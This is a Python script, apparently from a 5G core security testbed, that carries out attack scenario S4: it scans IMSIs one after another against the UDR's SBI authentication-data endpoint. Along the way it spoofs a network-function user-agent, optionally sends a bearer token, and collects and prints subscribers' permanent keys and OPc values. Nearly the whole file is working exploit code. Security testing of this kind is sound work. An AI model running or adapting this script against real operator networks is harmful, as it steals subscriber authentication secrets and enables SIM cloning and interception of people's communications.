#!/usr/bin/env python3
"""
S4_data_exfil_sbi.py — subscriber-data exfiltration over the SBI.

Threat: a compromised consumer NF queries the UDR (Nudr_DataRepository) directly over the SBI
      to collect subscriber authentication keys and subscription data in bulk. Because it calls
      the NF in the normal way, each request looks legitimate and only aggregate rate reveals it.
Endpoint: UDR `GET /nudr-dr/v1/subscription-data/{supi}/authentication-data/authentication-subscription`.
Chain: gain a foothold with S1 (rogue NF registration), then exfiltrate with S4.

Usage:
  python S4_data_exfil_sbi.py scan --base 999700000000001 --count 10   # sequential IMSI scan
  python S4_data_exfil_sbi.py one  --imsi 999700000000001
"""
from __future__ import annotations
import argparse
import json
import os
import sys
from pathlib import Path

from sbi_client import client_for  # noqa: E402
import common as C  # noqa: E402

UDR_AUTH = "/nudr-dr/v1/subscription-data/imsi-{supi}/authentication-data/authentication-subscription"


def _tag(s):
    return f"ATTACK/S4/{s}"


def _fetch(udr, supi, token=None):
    hdrs = []
    if token:
        hdrs.append(("authorization", f"Bearer {token}"))
    spoof = os.environ.get("SPOOF_UA")   # impersonate a compromised NF (e.g. SPOOF_UA=UDM)
    if spoof:
        hdrs.append(("user-agent", spoof))
    st, hd, body = udr.get(UDR_AUTH.format(supi=supi), headers=hdrs or None)
    k = opc = None
    if st == 200:
        try:
            j = json.loads(body)
            k = j.get("encPermanentKey")
            opc = j.get("encOpcKey")
        except Exception:
            pass
    return st, k, opc, body


def do_one(args):
    udr = client_for("udr")
    st, k, opc, body = _fetch(udr, args.imsi)
    C.emit(_tag("one"), "UDR authentication-data query", supi=args.imsi, status=st, k=k, opc=opc)
    if st != 200:
        C.emit(_tag("one"), "response body (debug)", body=body[:200].decode(errors="replace"))


def do_scan(args):
    udr = client_for("udr")
    base = int(args.base)
    token = getattr(args, "token", None)
    stolen, ok, denied = [], 0, 0
    C.emit(_tag("scan"), "sequential IMSI scan start",
           base=args.base, count=args.count, token=("yes" if token else "no"),
           technique="Data from Network Function")
    last_status = None
    for i in range(args.count):
        supi = str(base + i)
        st, k, opc, _ = _fetch(udr, supi, token=token)
        last_status = st
        if st == 200 and k:
            ok += 1
            stolen.append((supi, k, opc))
        elif st == 401 or st == 403:
            denied += 1
    C.emit(_tag("scan"), "scan result", queried=args.count, hit=ok,
           denied=denied, last_status=last_status,
           note="SUPI+K+OPc leaked via UDR SBI" if ok else "blocked (authorization control)")
    for supi, k, opc in stolen[:3]:
        C.emit(_tag("scan"), "leaked sample", supi=supi, k=k, opc=opc)
    if ok > 3:
        C.emit(_tag("scan"), "…", more=ok - 3)


def main():
    ap = argparse.ArgumentParser(description="subscriber-data exfiltration over the SBI (UDR)")
    sub = ap.add_subparsers(dest="cmd", required=True)
    o = sub.add_parser("one", help="query a single SUPI")
    o.add_argument("--imsi", default="999700000000001")
    s = sub.add_parser("scan", help="sequential IMSI scan")
    s.add_argument("--base", default="999700000000001")
    s.add_argument("--count", type=int, default=10)
    s.add_argument("--token", default=None, help="Bearer token")
    args = ap.parse_args()
    {"one": do_one, "scan": do_scan}[args.cmd](args)


if __name__ == "__main__":
    main()
